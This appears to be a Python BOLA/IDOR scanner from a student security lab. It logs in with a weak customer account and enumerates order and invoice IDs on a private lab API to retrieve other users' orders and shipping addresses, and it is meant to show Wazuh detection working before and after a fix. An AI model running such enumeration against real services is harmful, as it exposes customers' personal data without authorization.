#!/usr/bin/env python3
"""KB2 — BOLA (Broken Object Level Authorization) Scanner (chạy trên Kali).

Đăng nhập bằng tài khoản customer yếu (mặc định: trang:123456), rồi duyệt qua
dải order ID (1..N) bằng GET /api/orders/{id}. Với OBJECT_AUTHZ=off (Before), API
trả về đơn hàng của NGƯỜI KHÁC → BOLA thành công.

Ngoài ra, script cũng quét endpoint /api/orders/{id}/invoice — endpoint này CỐ Ý
không kiểm quyền sở hữu ở CẢ HAI trạng thái cờ (mô phỏng developer quên).

Before (BEHAVIOR_MODULE=off): API trả 200, không ghi bola_suspect → Wazuh không biết.
After  (BEHAVIOR_MODULE=on):  behavior.py đếm foreign access, vượt ngưỡng → ghi
                               bola_suspect → Wazuh rule cảnh báo.

    python3 kb2_bola.py --target https://192.168.50.30 --insecure
    python3 kb2_bola.py --target https://192.168.50.30 --insecure --user vy --pass qwerty --range 1-50
"""

import argparse
import json
import ssl
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
from http.cookiejar import CookieJar

RED = "\033[91m"
GREEN = "\033[92m"
YELLOW = "\033[93m"
CYAN = "\033[96m"
RESET = "\033[0m"


def login(target: str, username: str, password: str, ctx: ssl.SSLContext | None) -> tuple[str, str]:
    """Đăng nhập, trả (access_token, refresh_cookie)."""
    body = json.dumps({"username": username, "password": password}).encode()
    req = urllib.request.Request(
        f"{target}/auth/login",
        data=body,
        headers={"Content-Type": "application/json"},
    )
    # Dùng CookieJar để bắt Set-Cookie: refresh_token (HttpOnly)
    cj = CookieJar()
    opener = urllib.request.build_opener(
        urllib.request.HTTPCookieProcessor(cj),
        urllib.request.HTTPSHandler(context=ctx),
    )
    with opener.open(req, timeout=10) as resp:
        data = json.loads(resp.read())

    access_token = data["access_token"]
    refresh_cookie = None
    for cookie in cj:
        if cookie.name == "refresh_token":
            refresh_cookie = cookie.value
            break

    return access_token, refresh_cookie


def scan_orders(
    target: str,
    access_token: str,
    id_start: int,
    id_end: int,
    delay: float,
    ctx: ssl.SSLContext | None,
    scan_invoice: bool,
) -> None:
    """Quét dải order ID, in kết quả."""
    total = id_end - id_start + 1
    found = 0
    foreign = 0
    not_found = 0

    print(f"\n{CYAN}[*] Quét GET /api/orders/{{id}} — ID {id_start}..{id_end} ({total} ID){RESET}")
    print(f"{'─' * 60}")

    for oid in range(id_start, id_end + 1):
        # GET /api/orders/{id}
        req = urllib.request.Request(
            f"{target}/api/orders/{oid}",
            headers={"Authorization": f"Bearer {access_token}"},
        )
        try:
            with urllib.request.urlopen(req, context=ctx, timeout=10) as resp:
                order = json.loads(resp.read())
                found += 1
                # Nếu user_id khác mình → BOLA thành công
                owner = order.get("user_id", "?")
                status_ = order.get("status", "?")
                total_price = order.get("total", "?")
                print(f"  {GREEN}[ID {oid}] 200 OK — owner=user#{owner}, status={status_}, total={total_price}{RESET}")
        except urllib.error.HTTPError as exc:
            if exc.code == 404:
                not_found += 1
                if oid <= id_start + 5 or oid == id_end:
                    print(f"  {YELLOW}[ID {oid}] 404 (không tồn tại hoặc bị chặn){RESET}")
            else:
                print(f"  {RED}[ID {oid}] {exc.code}{RESET}")
        except OSError as exc:
            print(f"  {RED}[ID {oid}] LỖI: {exc}{RESET}")

        if delay > 0:
            time.sleep(delay)

    print(f"\n  Tìm thấy: {found}, Không tìm thấy/bị chặn: {not_found}")

    if not scan_invoice:
        return

    # Quét thêm /api/orders/{id}/invoice
    print(f"\n{CYAN}[*] Quét GET /api/orders/{{id}}/invoice — ID {id_start}..{id_end}{RESET}")
    print(f"{'─' * 60}")

    invoice_found = 0
    for oid in range(id_start, id_end + 1):
        req = urllib.request.Request(
            f"{target}/api/orders/{oid}/invoice",
            headers={"Authorization": f"Bearer {access_token}"},
        )
        try:
            with urllib.request.urlopen(req, context=ctx, timeout=10) as resp:
                inv = json.loads(resp.read())
                invoice_found += 1
                addr = inv.get("shipping_address", "?")
                total_price = inv.get("total", "?")
                print(f"  {GREEN}[ID {oid}] 200 INVOICE — total={total_price}, address={addr}{RESET}")
        except urllib.error.HTTPError as exc:
            if exc.code == 404:
                if oid <= id_start + 3 or oid == id_end:
                    print(f"  {YELLOW}[ID {oid}] 404{RESET}")
            else:
                print(f"  {RED}[ID {oid}] {exc.code}{RESET}")
        except OSError as exc:
            print(f"  {RED}[ID {oid}] LỖI: {exc}{RESET}")

        if delay > 0:
            time.sleep(delay)

    print(f"\n  Invoice lấy được: {invoice_found}")


def attack(target: str, username: str, password: str, id_range: str,
           delay: float, insecure: bool, scan_invoice: bool) -> None:
    ctx = ssl._create_unverified_context() if insecure else None

    print(f"{CYAN}[*] KB2 BOLA Scanner{RESET}")
    print(f"    Target : {target}")
    print(f"    User   : {username}")
    print(f"    Range  : {id_range}")
    print(f"    Invoice: {'có' if scan_invoice else 'không'}")

    # Bước 1: Đăng nhập
    print(f"\n{CYAN}[1] Đăng nhập...{RESET}")
    try:
        access_token, refresh_cookie = login(target, username, password, ctx)
    except (urllib.error.HTTPError, OSError) as exc:
        print(f"  {RED}Đăng nhập thất bại: {exc}{RESET}")
        sys.exit(1)

    print(f"  {GREEN}Đăng nhập thành công! Token: {access_token[:25]}…{RESET}")
    if refresh_cookie:
        print(f"  {GREEN}Refresh cookie: {refresh_cookie[:25]}…{RESET}")

    # Bước 2: Parse range
    parts = id_range.split("-")
    id_start = int(parts[0])
    id_end = int(parts[1]) if len(parts) > 1 else id_start

    # Bước 3: Quét
    start = time.time()
    scan_orders(target, access_token, id_start, id_end, delay, ctx, scan_invoice)
    elapsed = time.time() - start

    print(f"\n{'─' * 60}")
    print(f"{CYAN}[*] Hoàn tất trong {elapsed:.1f}s{RESET}")
    print(f"  → Kiểm tra Wazuh: log_type=behavior, event_type=bola_suspect")


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(description="KB2 BOLA scanner (lab đồ án).")
    parser.add_argument("--target", default="https://192.168.50.30", help="URL gốc")
    parser.add_argument("--user", default="trang", help="username đăng nhập (mặc định: trang)")
    parser.add_argument("--pass", dest="password", default="123456", help="password (mặc định: 123456)")
    parser.add_argument("--range", dest="id_range", default="1-20", help="dải order ID (mặc định: 1-20)")
    parser.add_argument("--delay", type=float, default=0.1, help="delay giữa request (giây)")
    parser.add_argument("--insecure", action="store_true", help="bỏ qua cert tự ký")
    parser.add_argument("--no-invoice", action="store_true", help="không quét invoice")
    args = parser.parse_args(argv)

    target = args.target.rstrip("/")
    attack(target, args.user, args.password, args.id_range, args.delay, args.insecure, not args.no_invoice)
    return 0


if __name__ == "__main__":
    sys.exit(main())
